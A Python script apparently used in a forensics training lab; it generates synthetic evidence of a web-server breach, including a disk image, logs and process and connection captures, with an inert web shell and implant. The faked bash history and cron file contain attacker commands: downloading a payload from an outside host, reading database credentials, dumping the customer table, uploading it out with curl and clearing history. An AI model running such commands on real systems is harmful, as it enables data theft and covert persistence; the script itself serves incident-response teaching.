#!/usr/bin/env python3
"""Lab 04-17: build the synthetic evidence for the WEB01 investigation.

  make_evidence.py <outdir>
Creates <outdir>/web01-root (a small file tree with controlled timestamps), packs it into an ext4 image
<outdir>/web01.img with mkfs.ext4 -d (no mounting, no root needed on most systems), and writes the volatile-data
captures (process list, connections) and network/IDS logs. The "web shell" is a harmless text file with a marker;
nothing in the case can execute. All addresses are RFC 1918 / RFC 5737.
"""
import os
import subprocess
import sys
from datetime import datetime, timezone

D = datetime(2026, 12, 27, tzinfo=timezone.utc)


def ts(h, m, day=27):
    return D.replace(day=day, hour=h, minute=m).timestamp()


FILES = [
    # path, content, mtime
    ("var/www/html/index.php", "<?php /* shop front page (lab) */ echo 'Lab shop'; ?>\n", ts(9, 0, 1)),
    ("var/www/html/upload.php", "<?php /* LAB: vulnerable upload handler - extension not checked */ ?>\n", ts(9, 0, 1)),
    ("var/www/html/config.php", "<?php $db_host='10.0.110.60'; $db_user='shop'; $db_pass=getenv('DB_PASS'); ?>\n", ts(9, 0, 1)),
    ("var/www/html/uploads/invoice-4471.pdf", "%PDF-1.4 lab sample\n", ts(10, 12)),
    ("var/www/html/uploads/img_2291.php",
     "<?php /* LAB-WEBSHELL-MARKER: training artefact, intentionally non-functional */ ?>\n", ts(14, 3)),
    ("etc/cron.d/php-sess-clean",
     "# LAB persistence artefact (inert): */10 * * * * www-data /tmp/.x/kworker-lab --beacon 203.0.113.200\n", ts(14, 21)),
    ("tmp/.x/kworker-lab", "LAB-IMPLANT-MARKER inert placeholder\n", ts(14, 19)),
    ("tmp/.x/db.tar.gz.part", "LAB placeholder for staged archive (customers table export)\n", ts(15, 2)),
    ("var/www/.bash_history",
     "id\nuname -a\ncat /var/www/html/config.php\nenv | grep DB_\ncurl -s http://203.0.113.200/k -o /tmp/.x/kworker-lab\n"
     "chmod +x /tmp/.x/kworker-lab\nmysqldump -h 10.0.110.60 -u shop -p shop customers | gzip > /tmp/.x/db.tar.gz.part\n"
     "curl -s -T /tmp/.x/db.tar.gz.part http://203.0.113.200/u\nhistory -c\n", ts(15, 9)),
    ("var/log/nginx/access.log",
     "198.51.100.66 - - [27/Dec/2026:14:01:12 +0000] \"GET /upload.php HTTP/1.1\" 200 512 \"-\" \"Mozilla/5.0\"\n"
     "198.51.100.66 - - [27/Dec/2026:14:02:55 +0000] \"POST /upload.php HTTP/1.1\" 200 87 \"-\" \"Mozilla/5.0\"\n"
     "198.51.100.66 - - [27/Dec/2026:14:03:40 +0000] \"GET /uploads/img_2291.php?c=id HTTP/1.1\" 200 54 \"-\" \"Mozilla/5.0\"\n"
     "198.51.100.66 - - [27/Dec/2026:14:10:02 +0000] \"GET /uploads/img_2291.php?c=cat%20config.php HTTP/1.1\" 200 210 \"-\" \"Mozilla/5.0\"\n"
     "10.0.10.50 - - [27/Dec/2026:14:30:00 +0000] \"GET /index.php HTTP/1.1\" 200 1200 \"-\" \"Mozilla/5.0\"\n"
     "198.51.100.66 - - [27/Dec/2026:15:01:30 +0000] \"GET /uploads/img_2291.php?c=mysqldump HTTP/1.1\" 200 12 \"-\" \"Mozilla/5.0\"\n",
     ts(15, 2)),
    ("var/log/auth.log",
     "Dec 27 14:25:11 web01 sudo: www-data : user NOT in sudoers ; TTY=unknown ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash\n"
     "Dec 27 15:12:40 web01 sshd[3101]: Accepted publickey for deploy from 10.0.99.5 port 51022 ssh2\n", ts(15, 13)),
]


def main():
    out = sys.argv[1]
    root = os.path.join(out, "web01-root")
    for rel, text, mtime in FILES:
        p = os.path.join(root, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w", encoding="utf-8") as fh:
            fh.write(text)
        os.utime(p, (mtime, mtime))
    for dirpath, _, _ in os.walk(root, topdown=False):
        os.utime(dirpath, (ts(9, 0, 1), ts(9, 0, 1)))
    img = os.path.join(out, "web01.img")
    if os.path.exists(img):
        os.remove(img)
    env = dict(os.environ, E2FSPROGS_FAKE_TIME=str(int(ts(18, 0))))
    subprocess.run(["mkfs.ext4", "-q", "-F", "-L", "WEB01", "-U", "6b1c2a00-0000-4000-8000-000000000417",
                    "-E", "hash_seed=6b1c2a00-0000-4000-8000-000000000417", "-d", root, img, "8M"], check=True, env=env)
    vol = {
        "volatile-pslist.csv": "pid,ppid,user,start_utc,cmdline\n412,1,root,2026-12-01T09:00:00Z,/usr/sbin/nginx\n"
                               "977,412,www-data,2026-12-27T13:58:00Z,php-fpm: pool www\n"
                               "3320,1,www-data,2026-12-27T14:22:05Z,/tmp/.x/kworker-lab --beacon 203.0.113.200\n"
                               "3415,977,www-data,2026-12-27T15:01:31Z,sh -c mysqldump -h 10.0.110.60 ...\n",
        "volatile-netconns.csv": "proto,local,remote,state,pid\ntcp,10.0.150.20:443,198.51.100.66:50211,ESTABLISHED,977\n"
                                 "tcp,10.0.150.20:41870,203.0.113.200:80,ESTABLISHED,3320\n"
                                 "tcp,10.0.150.20:33012,10.0.110.60:3306,TIME_WAIT,3415\n",
        "ids-alerts.jsonl": "{\"ts\":\"2026-12-27T14:02:55Z\",\"sid\":2200001,\"msg\":\"LAB PHP file upload to web root\",\"src\":\"198.51.100.66\",\"dst\":\"10.0.150.20\"}\n"
                            "{\"ts\":\"2026-12-27T15:03:10Z\",\"sid\":2200002,\"msg\":\"LAB large HTTP PUT outbound from DMZ\",\"src\":\"10.0.150.20\",\"dst\":\"203.0.113.200\"}\n",
        "fw.log": "Dec 27 14:21:58 fw01 kernel: FWD-ALLOW IN=ens4.150 OUT=wan SRC=10.0.150.20 DST=203.0.113.200 PROTO=TCP DPT=80\n"
                  "Dec 27 15:01:31 fw01 kernel: FWD-ALLOW IN=ens4.150 OUT=ens4.110 SRC=10.0.150.20 DST=10.0.110.60 PROTO=TCP DPT=3306\n"
                  "Dec 27 15:03:09 fw01 kernel: FWD-ALLOW IN=ens4.150 OUT=wan SRC=10.0.150.20 DST=203.0.113.200 PROTO=TCP DPT=80\n",
        "vuln-scan.csv": "asset,finding,cvss,first_seen\nweb01,Unrestricted file upload in upload.php (no extension/content check),9.8,2026-11-30\n",
    }
    for name, text in vol.items():
        with open(os.path.join(out, name), "w", encoding="utf-8") as fh:
            fh.write(text)
    print(f"evidence written to {out}: web01.img ({os.path.getsize(img)} bytes) + {len(vol)} logs/captures")


if __name__ == "__main__":
    main()
